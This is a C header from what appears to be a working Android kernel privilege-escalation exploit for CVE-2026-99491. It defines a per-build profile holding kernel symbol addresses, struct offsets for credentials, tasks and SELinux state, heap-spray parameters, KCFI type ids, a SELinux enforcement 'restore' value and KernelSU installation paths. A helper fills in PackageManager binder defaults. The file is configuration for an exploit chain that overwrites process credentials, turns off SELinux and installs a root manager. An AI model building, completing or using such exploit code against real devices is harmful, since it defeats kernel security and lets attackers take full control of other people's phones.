/*
 * CVE-2026-99491 runtime profile (flat JSON object).
 *
 * One profile describes one exact kernel build.  The binary loads it at
 * runtime (`--profile PATH`, env CVE99491_PROFILE, or the workdir
 * profile.json), so no kernel address or struct offset is compiled in.
 * The struct is shared by tool.c (which parses the JSON) and ksu_boot.c
 * (which uses the KSU paths); the parser itself lives in tool.c.
 *
 * Every key below is a top-level JSON key.  64-bit addresses are hex
 * strings; small integers are JSON numbers (strings are also accepted).
 */
#ifndef CVE99491_PROFILE_H
#define CVE99491_PROFILE_H

#include <stdio.h>

/* Default locations.  The workdir is the bootstrap constant: it is where
 * profile.json, the ko-syms table and the RUN/PARKED markers live. */
#define CVE99491_WORKDIR         "/data/local/tmp/cve99491"
#define CVE99491_PROFILE_DEFAULT CVE99491_WORKDIR "/profile.json"
#define CVE99491_PROFILE_ENV     "CVE99491_PROFILE"

/* Runtime buffer ceilings. */
#define CVE99491_CRED_MAX        256
#define CVE99491_SPRAY_PAIRS_MAX 64

struct cve99491_profile {
    /* Identity. */
    unsigned int format;
    char cve[32];
    char release[128];
    char arch[32];
    char label[96];
    unsigned int verified;
    unsigned int page_size;

    /* Link-time kernel symbols (VAs; the boot slide is added later). */
    unsigned long long sym_uhid_worker;
    unsigned long long sym_ihe_default;
    unsigned long long sym_inject_event;
    unsigned long long sym_selinux_state;
    unsigned long long sym_init_cred;
    unsigned long long sym_per_cpu_offset;
    unsigned long long sym_runqueues;
    unsigned long long sym_input_dev_list;

    /* Leak/trace selectors and KCFI type ids. */
    unsigned long long cred_site_low21;
    unsigned long long kcfi_handle_events;
    unsigned long long kcfi_handler_event;

    /* Layout selectors (fake objects inside the anchor input_buf). */
    unsigned int c_off_h;
    unsigned int c_off_p;
    unsigned int c_off_d;
    unsigned int c_off_e;
    unsigned int c_off_scratch;
    unsigned int c_off_fake;

    /* struct task_struct / rq layout. */
    unsigned int ts_off_cred;
    unsigned int ts_off_real_cred;
    unsigned int ts_off_comm;
    unsigned int rq_off_curr;
    unsigned int rq_off_idle;

    /* struct uhid_device layout. */
    unsigned int uhid_input_buf_data_off;
    unsigned int uhid_waitq_head_off;
    unsigned int uhid_outq_off;
    unsigned int uhid_rd_data_off;   /* UHID_CREATE2 的 kmemdup 缓冲（A″ 宿主）；
                                        * rd_host_hunt 已剔除，tool 不再读它，
                                        * 保留只为不破坏 35 个内置档的格式。 */
    unsigned int uhid_worker_off;
    unsigned int uhid_worker_func_off;
    unsigned int uhid_serial_read_base_off;
    unsigned int uhid_waitq_self;

    /* struct input_dev / input_handle / input_handler layout. */
    unsigned int input_dev_size;
    unsigned int input_dev_evbit_off;
    unsigned int input_dev_swbit_off;
    unsigned int input_dev_grab_off;
    unsigned int input_dev_event_lock_off;
    unsigned int input_dev_num_vals_off;
    unsigned int input_dev_max_vals_off;
    unsigned int input_dev_vals_off;
    unsigned int input_dev_absbit_off;
    unsigned int input_dev_absinfo_off;
    unsigned int input_dev_event_off;
    unsigned int input_dev_hlist_off;
    unsigned int input_dev_inhibited_off;
    unsigned int input_dev_id_off;
    unsigned int input_dev_node_off;
    unsigned int absinfo_size;
    unsigned int input_handle_size;
    unsigned int input_handle_dev_off;
    unsigned int input_handle_handler_off;
    unsigned int input_handle_events_off;
    unsigned int input_handler_event_off;

    /* struct cred layout.  `cred_req` is the cred_jar bytes_req seen in the
     * tracepoint; `cred_bytes` is sizeof(struct cred). */
    unsigned int cred_req;
    unsigned int cred_bytes;
    unsigned int cred_uid_off;
    unsigned int cred_euid_off;
    unsigned int cred_securebits_off;
    unsigned int cred_cap_permitted_off;
    unsigned int cred_cap_effective_off;
    unsigned int cred_cap_bset_off;
    unsigned int cred_security_off;
    unsigned int cred_user_off;
    unsigned int cred_user_ns_off;
    unsigned int cred_rcu_off;
    unsigned int cred_rcu_size;

    /* struct selinux_state layout, target domain and the EV_ABS restore
     * payload. */
    unsigned int selinux_enforcing_off;
    unsigned int selinux_initialized_off;
    unsigned int selinux_restore_value;
    char selinux_shell_domain[64];

    /* Capability ABI. */
    unsigned int cap_last_cap;
    unsigned long long cap_full_mask;

    /* Spray geometry/defaults (CLI overrides count/spread/cpu).
     * burst_min comes from field calibration, not derived from BTF;
     * skb_req is ALIGN(spray_len,64)+ALIGN(sizeof(skb_shared_info),64)
     * and lets the tracefs oracle match skb data allocations only. */
    unsigned int spray_pairs;
    unsigned int spray_len;
    unsigned int spray_count;
    unsigned int spray_spread_ms;
    unsigned int spray_burst_min;
    unsigned int spray_burst_step;
    unsigned int spray_wait_ms;
    unsigned int spray_hold_wait_ms;
    unsigned int spray_fill;
    unsigned int spray_trigger_rounds;
    unsigned int spray_respray_rounds; /* blind chain caps this at 3 */
    unsigned int spray_cpu;
    unsigned int spray_skb_req;

    /* Native PackageManager binder ABI (OS-level; optional defaults). */
    char pm_binder_lib[64];
    char pm_service[64];
    char pm_interface[128];
    unsigned int pm_txn_get_application_info;
    unsigned int pm_txn_get_package_info;
    unsigned int pm_user_id;

    /* KernelSU manager, paths and loader strings. */
    char ksu_manager[96];
    char ksu_manager_apk_root[96];
    char ksu_workdir[192];
    char ksu_module_name[64];
    char ksu_ksud_name[64];
    char ksu_ksud_path[192];
    char ksu_ksu_bin_dir[192];
    char ksu_modules_dir[192];
    char ksu_lib_subpath[96];
    char ksu_lib_subpath_v8a[96];
};

/*
 * Known-good PackageManager ABI values.  They are a last-resort fallback
 * for profiles that omit pm_* (or for `pm-probe` without a profile), never
 * an implicit VERIFIED claim: the caller must announce the fallback.
 * Returns 1 when it filled at least one missing field.
 */
static inline int cve99491_profile_pm_assumed(struct cve99491_profile *p)
{
    int filled = 0;

    if (!p->pm_binder_lib[0]) {
        snprintf(p->pm_binder_lib, sizeof(p->pm_binder_lib), "%s",
                 "libbinder_ndk.so");
        filled = 1;
    }
    if (!p->pm_service[0]) {
        snprintf(p->pm_service, sizeof(p->pm_service), "%s", "package");
        filled = 1;
    }
    if (!p->pm_interface[0]) {
        snprintf(p->pm_interface, sizeof(p->pm_interface), "%s",
                 "android.content.pm.IPackageManager");
        filled = 1;
    }
    if (!p->pm_txn_get_application_info) {
        p->pm_txn_get_application_info = 9;
        filled = 1;
    }
    if (!p->pm_txn_get_package_info) {
        p->pm_txn_get_package_info = 3;
        filled = 1;
    }
    if (!p->ksu_manager[0]) {
        snprintf(p->ksu_manager, sizeof(p->ksu_manager), "%s",
                 "me.weishu.kernelsu");
        filled = 1;
    }
    return filled;
}

#endif /* CVE99491_PROFILE_H */
